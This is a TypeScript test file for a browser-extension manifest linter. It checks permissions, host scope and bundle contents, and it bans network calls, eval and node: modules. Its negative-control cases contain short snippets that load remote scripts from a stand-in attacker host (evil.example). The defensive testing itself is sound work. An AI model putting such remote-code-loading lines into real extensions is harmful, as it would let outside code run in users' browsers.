import { describe, expect, it } from "vitest";
import { lintManifest, lintOffscreen, lintOffscreenDocument } from "./manifest-lint.ts";
import { BUDGET_GZ_BYTES, evaluateSize } from "./size-gate.ts";

const GOOD_BUNDLE =
  'const o={noScriptStartedPostMessage:!0};this.options?.noScriptStartedPostMessage||window.postMessage("x","*");';
const good = {
  manifest_version: 3,
  permissions: ["offscreen"],
  host_permissions: ["https://codeload.github.com/*"],
  content_scripts: [{ matches: ["https://github.com/*"], js: ["content-scripts/content.js"] }],
};
const read = (src: string) => () => src;
const lint = (m: unknown, src = GOOD_BUNDLE) => lintManifest(m, read(src));

describe("lintManifest", () => {
  it("accepts the expected manifest and bundle", () => {
    expect(lint(good)).toEqual([]);
  });
  it.each([
    ["permissions (extra tabs)", { ...good, permissions: ["offscreen", "tabs"] }, "permissions must be exactly"],
    [
      "permissions (extra scripting)",
      { ...good, permissions: ["offscreen", "scripting"] },
      "permissions must be exactly",
    ],
    ["permissions (extra storage)", { ...good, permissions: ["offscreen", "storage"] }, "permissions must be exactly"],
    ["permissions (offscreen missing)", { ...good, permissions: [] }, "permissions must be exactly"],
    ["permissions (absent)", { ...good, permissions: undefined }, "permissions must be exactly"],
    ["permissions (not an array)", { ...good, permissions: "offscreen" }, "permissions must be exactly"],
    ["host_permissions (wildcard)", { ...good, host_permissions: ["https://*/*"] }, "host_permissions must be exactly"],
    [
      "host_permissions (<all_urls>)",
      { ...good, host_permissions: ["<all_urls>"] },
      "host_permissions must be exactly",
    ],
    [
      "host_permissions (http)",
      { ...good, host_permissions: ["http://codeload.github.com/*"] },
      "host_permissions must be exactly",
    ],
    [
      "host_permissions (api.github.com)",
      { ...good, host_permissions: ["https://codeload.github.com/*", "https://api.github.com/*"] },
      "host_permissions must be exactly",
    ],
    [
      "host_permissions (other github subdomain)",
      { ...good, host_permissions: ["https://raw.github.com/*"] },
      "host_permissions must be exactly",
    ],
    [
      "host_permissions (github wildcard subdomain)",
      { ...good, host_permissions: ["https://*.github.com/*"] },
      "host_permissions must be exactly",
    ],
    ["host_permissions (empty)", { ...good, host_permissions: [] }, "host_permissions must be exactly"],
    ["host_permissions (absent)", { ...good, host_permissions: undefined }, "host_permissions must be exactly"],
    ["optional_host_permissions", { ...good, optional_host_permissions: ["https://*/*"] }, "optional_host_permissions"],
    ["web_accessible_resources", { ...good, web_accessible_resources: [] }, "web_accessible_resources"],
    [
      "web_accessible_resources (non-empty)",
      { ...good, web_accessible_resources: [{ resources: ["offscreen.html"], matches: ["https://github.com/*"] }] },
      "web_accessible_resources",
    ],
    ["externally_connectable", { ...good, externally_connectable: { matches: [] } }, "externally_connectable"],
    ["manifest_version", { ...good, manifest_version: 2 }, "manifest_version must be 3"],
    [
      "content_scripts matches",
      { ...good, content_scripts: [{ matches: ["<all_urls>"], js: ["a.js"] }] },
      "content_scripts must be one entry",
    ],
    ["content_scripts count (none)", { ...good, content_scripts: [] }, "content_scripts must be one entry"],
    [
      "content_scripts count (two)",
      { ...good, content_scripts: [good.content_scripts[0], good.content_scripts[0]] },
      "content_scripts must be one entry",
    ],
  ])("rejects a bad %s", (_name, m, fragment) => {
    expect(lint(m).join("\n")).toContain(fragment);
  });
  it("accepts exactly the founder-approved permissions (offscreen, codeload.github.com) and nothing else", () => {
    expect(lint(good)).toEqual([]);
    expect(good.permissions).toEqual(["offscreen"]);
    expect(good.host_permissions).toEqual(["https://codeload.github.com/*"]);
  });
  it.each([
    ["XMLHttpRequest", "new XMLHttpRequest()"],
    ["WebSocket", "new WebSocket('x')"],
    ["sendBeacon", "navigator.sendBeacon('x')"],
  ])("rejects %s in the bundle", (_name, snippet) => {
    expect(lint(good, `${GOOD_BUNDLE}${snippet}`).join()).toContain("network");
  });
  it("rejects a gated postMessage when the opt-out is missing, and an opt-out with an extra ungated call", () => {
    expect(lint(good, 'this.options?.noScriptStartedPostMessage||window.postMessage("x","*");').join()).toContain(
      "optedOut=false",
    );
    expect(lint(good, `${GOOD_BUNDLE}window.postMessage(1,"*");`).join()).toContain("found 2");
  });
  it.each([
    ["content_scripts not an array", { ...good, content_scripts: "x" }],
    ["entry not an object", { ...good, content_scripts: [null] }],
    ["js not an array", { ...good, content_scripts: [{ matches: ["https://github.com/*"], js: "a.js" }] }],
    ["js entry not a string", { ...good, content_scripts: [{ matches: ["https://github.com/*"], js: ["a.js", 5] }] }],
    [
      "css not an array",
      { ...good, content_scripts: [{ matches: ["https://github.com/*"], js: ["a.js"], css: "x.css" }] },
    ],
  ])("fails closed on a malformed shape: %s", (_name, m) => {
    expect(lint(m).length).toBeGreaterThan(0);
    expect(evaluateSize(m, () => 1).ok).toBe(false);
  });
  it("rejects a bundle without the postMessage opt-out (negative control)", () => {
    const errs = lint(
      good,
      'this.options?.noScriptStartedPostMessage||window.postMessage("x","*");noScriptStartedPostMessage:!1',
    );
    expect(errs.join()).toContain("optedOut=false");
  });
  it("rejects an extra, ungated postMessage", () => {
    expect(lint(good, `${GOOD_BUNDLE}window.postMessage(1,"*");`).join()).toContain("postMessage must be opted out");
  });
  it("rejects eval, new Function and network calls in the bundle", () => {
    expect(lint(good, `${GOOD_BUNDLE}eval("1")`).join()).toContain("eval");
    expect(lint(good, `${GOOD_BUNDLE}new Function("1")`).join()).toContain("eval");
    expect(lint(good, `${GOOD_BUNDLE}fetch("x")`).join()).toContain("network");
  });
  it("rejects node: modules and tooling paths in the bundle (CIB-40)", () => {
    expect(lint(good, `${GOOD_BUNDLE}import x from "node:fs"`).join()).toContain("node: module");
    expect(lint(good, `${GOOD_BUNDLE}var p="tools/bench/x"`).join()).toContain("tooling paths");
  });
  it("rejects TypeScript compiler residue in the content script bundle (ADR-0006)", () => {
    expect(lint(good, `${GOOD_BUNDLE}var k=ts.SyntaxKind;`).join()).toContain("TypeScript compiler residue");
  });
  it("lints the background service worker bundle too", () => {
    const withWorker = { ...good, background: { service_worker: "background.js" } };
    const lintWorker = (src: string) =>
      lintManifest(withWorker, (rel) => (rel === "background.js" ? src : GOOD_BUNDLE));
    expect(lintWorker("fetch('x');var a=1;")).toEqual([]);
    expect(lintWorker('import ts from "typescript";').join()).toContain("background.js: bundle contains TypeScript");
    expect(lintWorker('import x from "node:fs"').join()).toContain("background.js: bundle references a node: module");
    expect(lintWorker("eval('1')").join()).toContain("background.js must not use eval");
    const unreadable = lintManifest(withWorker, (rel) => {
      if (rel === "background.js") throw new Error("ENOENT");
      return GOOD_BUNDLE;
    });
    expect(unreadable.join()).toContain("cannot read declared service worker");
  });
  it("reports an unreadable declared bundle instead of passing", () => {
    const errs = lintManifest(good, () => {
      throw new Error("ENOENT");
    });
    expect(errs.join()).toContain("cannot read declared content script");
  });
  it("does not crash on a non-object manifest", () => {
    expect(lintManifest(null, read(""))).toEqual(["manifest is not an object"]);
  });
});

describe("evaluateSize", () => {
  it("passes under budget and reports sizes", () => {
    const r = evaluateSize(good, () => 1500);
    expect(r).toMatchObject({ ok: true, totalGz: 1500 });
  });
  it("fails over budget and passes exactly at budget", () => {
    expect(evaluateSize(good, () => BUDGET_GZ_BYTES + 1).ok).toBe(false);
    expect(evaluateSize(good, () => BUDGET_GZ_BYTES).ok).toBe(true);
  });
  it("fails closed when no content script is declared", () => {
    expect(evaluateSize({ manifest_version: 3 }, () => 1).ok).toBe(false);
  });
  it("fails when a declared file is missing", () => {
    expect(evaluateSize(good, () => null).errors.join()).toContain("missing");
  });
  it("sums css as well as js", () => {
    const m = { content_scripts: [{ matches: [], js: ["a.js"], css: ["a.css"] }] };
    expect(evaluateSize(m, () => 100).totalGz).toBe(200);
  });
});

describe("lintOffscreen (network ban)", () => {
  const html = '<!doctype html><script type="module" src="/chunks/offscreen-abc.js"></script>';
  const lintDoc = (js: string, doc = html) => lintOffscreenDocument(doc, () => js);
  it("accepts an inert document and bundle", () => {
    expect(lintDoc("var a=1;")).toEqual([]);
    expect(lintOffscreen("export{};")).toEqual([]);
  });
  it.each([
    ["fetch", "fetch('https://codeload.github.com/x')"],
    ["globalThis.fetch", "globalThis.fetch(u)"],
    ["XMLHttpRequest", "new XMLHttpRequest()"],
    ["WebSocket", "new WebSocket('wss://x')"],
    ["EventSource", "new EventSource('/e')"],
    ["sendBeacon", "navigator.sendBeacon('x')"],
    ["importScripts remote", "importScripts('https://evil.example/a.js')"],
    ["importScripts protocol-relative", "importScripts('//evil.example/a.js')"],
    ["importScripts non-literal", "importScripts(u)"],
    ["import() remote", "import('https://evil.example/a.js')"],
    ["eval", "eval('1')"],
  ])("rejects %s in the offscreen bundle (negative control)", (_n, snippet) => {
    expect(lintDoc(`var a=1;${snippet}`).length).toBeGreaterThan(0);
  });
  it("allows importScripts of a local literal file", () => {
    expect(lintOffscreen("importScripts('analyzer-worker.js')")).toEqual([]);
  });
  it("rejects node: and typescript-free residue rules like other bundles", () => {
    expect(lintDoc('import x from "node:fs"').join()).toContain("node: module");
  });
  it("rejects an inline script, a remote script, a missing script and an unreadable one", () => {
    expect(lintDoc("", "<script>1</script>").join()).toContain("inline script");
    expect(lintDoc("", '<script src="https://evil.example/a.js"></script>').join()).toContain("remote script");
    expect(lintDoc("", "<html></html>").join()).toContain("references no script");
    const unreadable = lintOffscreenDocument(html, () => {
      throw new Error("ENOENT");
    });
    expect(unreadable.join()).toContain("cannot read offscreen script");
  });
});
